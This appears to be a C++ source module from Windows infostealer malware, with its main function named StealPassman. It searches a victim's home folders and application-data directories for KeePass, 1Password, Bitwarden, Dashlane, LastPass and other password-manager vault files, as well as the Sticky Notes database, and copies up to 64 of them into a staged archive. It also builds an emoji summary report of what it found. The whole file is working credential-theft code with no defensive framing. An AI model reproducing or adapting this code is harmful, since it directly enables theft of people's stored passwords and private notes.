#include "passman.h"
#include "../utils/str.h"
#include <windows.h>
#include <filesystem>
#include <fstream>
#include <algorithm>
#include <cctype>
#include <set>

namespace fs = std::filesystem;

static const size_t kMaxFile = 16 * 1024 * 1024;
static const uint64_t kMaxTotal = 64 * 1024 * 1024;
static const int kMaxFiles = 64;

static std::string PEnv(const wchar_t* name) {
    wchar_t b[32767];
    DWORD n = GetEnvironmentVariableW(name, b, 32767);
    if (!n || n >= 32767) return {};
    return WideToUtf8(std::wstring(b, n));
}
static std::string PLower(std::string s) {
    for (auto& c : s) c = (char)tolower((unsigned char)c);
    return s;
}
static std::string PClean(std::string s) {
    for (auto& c : s) {
        if (c == '\r' || c == '\n' || c == '\t') c = ' ';
        else if ((unsigned char)c < 0x20) c = ' ';
    }
    std::string o;
    bool sp = true;
    for (char c : s) {
        if (c == ' ') { if (!sp) o += c; sp = true; }
        else { o += c; sp = false; }
    }
    while (!o.empty() && o.front() == ' ') o.erase(o.begin());
    while (!o.empty() && o.back() == ' ') o.pop_back();
    if (o.size() > 160) o.resize(160);
    return o;
}
static bool PHasFile(const std::string& p) {
    std::error_code ec;
    return fs::is_regular_file(p, ec);
}
static bool PIsDir(const std::string& p) {
    std::error_code ec;
    return fs::is_directory(p, ec);
}
static std::string PSafe(std::string s) {
    for (auto& c : s) {
        bool ok = (c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') ||
                  (c >= '0' && c <= '9') || c == '-' || c == '_' || c == '.';
        if (!ok) c = '_';
    }
    if (s.empty()) s = "_";
    if (s.size() > 80) s.resize(80);
    return s;
}

struct PCtx {
    PassmanOut* o = nullptr;
    uint64_t total = 0;
    std::set<std::string> seen;
};

static void PVault(PCtx& c, const std::string& tag, const std::string& path, uint64_t sz) {
    std::string mb;
    if (sz >= 1024 * 1024) {
        char b[32];
        snprintf(b, sizeof(b), "%.1fMB", (double)sz / (1024.0 * 1024.0));
        mb = b;
    } else {
        mb = std::to_string(sz / 1024) + "KB";
    }
    std::string t = tag + ": " + path + " (" + mb + ")";
    t = PClean(t);
    if (t.size() > 160) t.resize(160);
    auto& v = c.o->vaults;
    if (std::find(v.begin(), v.end(), t) == v.end() && v.size() < 32)
        v.push_back(t);
}

static void PAddBuf(PCtx& c, const std::string& rel, const uint8_t* d, size_t n,
                    const std::string& tag, const std::string& srcPath) {
    if (n == 0 || n > kMaxFile) return;
    if ((int)c.o->files.size() >= kMaxFiles) return;
    if (c.total + n > kMaxTotal) return;
    if (c.seen.count(rel)) return;
    c.seen.insert(rel);
    PassFile f;
    f.rel = rel;
    f.data.assign(d, d + n);
    c.total += n;
    c.o->files.push_back(std::move(f));
    c.o->found = true;
    PVault(c, tag, srcPath, (uint64_t)n);
}

static void PAddFile(PCtx& c, const std::string& full, const std::string& rel, const std::string& tag) {
    if (full.empty() || !PHasFile(full)) return;
    std::error_code ec;
    auto sz = fs::file_size(full, ec);
    if (ec || sz == 0 || sz > kMaxFile) return;
    std::ifstream f(full, std::ios::binary);
    if (!f) return;
    std::string b((std::istreambuf_iterator<char>(f)), std::istreambuf_iterator<char>());
    if (b.empty()) return;
    PAddBuf(c, rel, (const uint8_t*)b.data(), b.size(), tag, full);
}

// Barre un dir (no recursivo salvo flag) copiando por extension
static void PDir(PCtx& c, const std::string& dir, const std::string& zipPre,
                 bool recursive, int maxFiles, const char** exts, int nexts,
                 const std::string& tag) {
    if (!PIsDir(dir)) return;
    std::error_code ec;
    int n = 0;
    auto take = [&](const fs::path& p) -> bool {
        if (n >= maxFiles || c.total >= kMaxTotal) return false;
        std::string fn;
        try { fn = p.filename().string(); } catch (...) { return true; }
        if (fn.empty() || fn[0] == '.') return true;
        std::string fl = PLower(fn);
        bool ok = (nexts == 0);
        for (int k = 0; k < nexts && !ok; k++) {
            size_t el = strlen(exts[k]);
            if (fl.size() >= el && fl.compare(fl.size() - el, el, exts[k]) == 0) ok = true;
        }
        if (!ok) return true;
        std::string full;
        try { full = p.string(); } catch (...) { return true; }
        std::error_code ec3;
        auto sz = fs::file_size(p, ec3);
        if (ec3 || sz == 0 || sz > kMaxFile) return true;
        std::ifstream f(full, std::ios::binary);
        if (!f) return true;
        std::string b((std::istreambuf_iterator<char>(f)), std::istreambuf_iterator<char>());
        if (b.empty()) return true;
        size_t before = c.o->files.size();
        PAddBuf(c, zipPre + "/" + PSafe(fn), (const uint8_t*)b.data(), b.size(), tag, full);
        if (c.o->files.size() > before) n++;
        return true;
    };
    if (recursive) {
        fs::recursive_directory_iterator it(dir, ec);
        if (ec) return;
        for (auto& e : it) {
            std::error_code ec2;
            bool reg = false;
            try { reg = e.is_regular_file(ec2); } catch (...) { reg = false; }
            if (!reg || ec2) continue;
            if (!take(e.path())) break;
        }
    } else {
        fs::directory_iterator it(dir, ec);
        if (ec) return;
        for (auto& e : it) {
            std::error_code ec2;
            if (!e.is_regular_file(ec2) || ec2) continue;
            if (!take(e.path())) break;
        }
    }
}

// Busca *.kdbx / *.kdb solo en nivel superior de un dir (Desktop/Documents/Downloads)
static void PSweepKeys(PCtx& c, const std::string& dir) {
    if (!PIsDir(dir)) return;
    std::error_code ec;
    int n = 0;
    for (fs::directory_iterator it(dir, ec); !ec && it != fs::directory_iterator() && n < 16; it.increment(ec)) {
        std::error_code ec2;
        if (!it->is_regular_file(ec2) || ec2) continue;
        std::string fn;
        try { fn = it->path().filename().string(); } catch (...) { continue; }
        std::string fl = PLower(fn);
        bool kdbx = fl.size() >= 5 && fl.compare(fl.size() - 5, 5, ".kdbx") == 0;
        bool kdb = fl.size() >= 4 && fl.compare(fl.size() - 4, 4, ".kdb") == 0;
        if (!kdbx && !kdb) continue;
        PAddFile(c, it->path().string(), "Vaults/KeePass/" + PSafe(fn), "KeePass");
        n++;
    }
}

PassmanOut StealPassman() {
    PassmanOut o;
    PCtx c;
    c.o = &o;
    try {
        std::string home = PEnv(L"USERPROFILE");
        std::string appdata = PEnv(L"APPDATA");
        std::string local = PEnv(L"LOCALAPPDATA");
        static const char* kDb[] = {".kdbx", ".kdb", ".json", ".db", ".sqlite", ".vault", ".opvault", ".config", ".xml", ".dat"};

        // KeePass: barrido + config
        if (!home.empty()) {
            PSweepKeys(c, home + "\\Desktop");
            PSweepKeys(c, home + "\\Documents");
            PSweepKeys(c, home + "\\Downloads");
        }
        if (!appdata.empty()) {
            PAddFile(c, appdata + "\\KeePass\\KeePass.config.xml", "Vaults/KeePass/KeePass.config.xml", "KeePass");
            PDir(c, appdata + "\\KeePass", "Vaults/KeePass", false, 8, kDb, 10, "KeePass");
            PDir(c, appdata + "\\KeePassXC", "Vaults/KeePassXC", false, 8, kDb, 10, "KeePassXC");
        }

        // 1Password (desktop v8: sqlite + config)
        if (!local.empty()) {
            PDir(c, local + "\\1Password\\data", "Vaults/1Password", false, 12, kDb, 10, "1Password");
            PDir(c, local + "\\1Password", "Vaults/1Password", false, 8, kDb, 10, "1Password");
        }
        if (!appdata.empty()) {
            PDir(c, appdata + "\\1Password", "Vaults/1Password-App", false, 8, kDb, 10, "1Password");
        }

        // Bitwarden desktop (data.json = vault cifrado, igual vale)
        if (!appdata.empty()) {
            PAddFile(c, appdata + "\\Bitwarden\\data.json", "Vaults/Bitwarden/data.json", "Bitwarden");
            PDir(c, appdata + "\\Bitwarden", "Vaults/Bitwarden", false, 8, kDb, 10, "Bitwarden");
        }
        if (!local.empty()) {
            PDir(c, local + "\\Bitwarden", "Vaults/Bitwarden-Local", false, 8, kDb, 10, "Bitwarden");
        }

        // Otros gestores (best effort)
        if (!appdata.empty()) {
            PDir(c, appdata + "\\Dashlane", "Vaults/Dashlane", false, 8, kDb, 10, "Dashlane");
            PDir(c, appdata + "\\Keeper", "Vaults/Keeper", false, 8, kDb, 10, "Keeper");
            PDir(c, appdata + "\\RoboForm", "Vaults/RoboForm", false, 8, kDb, 10, "RoboForm");
            PDir(c, appdata + "\\Enpass", "Vaults/Enpass", false, 8, kDb, 10, "Enpass");
            PDir(c, appdata + "\\LastPass", "Vaults/LastPass", false, 8, kDb, 10, "LastPass");
            PDir(c, appdata + "\\Sticky Password", "Vaults/StickyPassword", false, 8, kDb, 10, "StickyPassword");
        }

        // Sticky Notes (suele guardar passwords en claro en plum.sqlite)
        if (!local.empty()) {
            std::string pkgs = local + "\\Packages";
            if (PIsDir(pkgs)) {
                std::error_code ec;
                fs::directory_iterator it(pkgs, ec);
                if (!ec) for (auto& e : it) {
                    std::error_code ec2;
                    if (!e.is_directory(ec2) || ec2) continue;
                    std::string dn;
                    try { dn = e.path().filename().string(); } catch (...) { continue; }
                    if (PLower(dn).find("stickynotes") == std::string::npos) continue;
                    std::string plum = e.path().string() + "\\LocalState\\plum.sqlite";
                    if (PHasFile(plum))
                        PAddFile(c, plum, "Vaults/StickyNotes/plum.sqlite", "StickyNotes");
                    break;
                }
            }
        }

        o.nfiles = (long)o.files.size();
    } catch (...) {}

    std::string r = "\xF0\x9F\x94\x90 Vaults \xF0\x9F\x94\x90\n";
    if (!o.found && o.files.empty()) {
        r += "  \xE2\x80\xA2 No password-manager vaults found";
    } else {
        r += "  \xE2\x80\xA2 vaults=" + std::to_string(o.vaults.size()) +
             " files=" + std::to_string(o.nfiles);
        size_t n = o.vaults.size() > 12 ? 12 : o.vaults.size();
        for (size_t i = 0; i < n; i++) r += "\n  \xE2\x80\xA2 " + PClean(o.vaults[i]);
        if (o.vaults.size() > n)
            r += "\n  \xE2\x80\xA2 ...+" + std::to_string(o.vaults.size() - n) + " more";
    }
    o.summary = r;
    return o;
}

std::string BuildPassmanMsg(const PassmanOut& p) { return p.summary; }
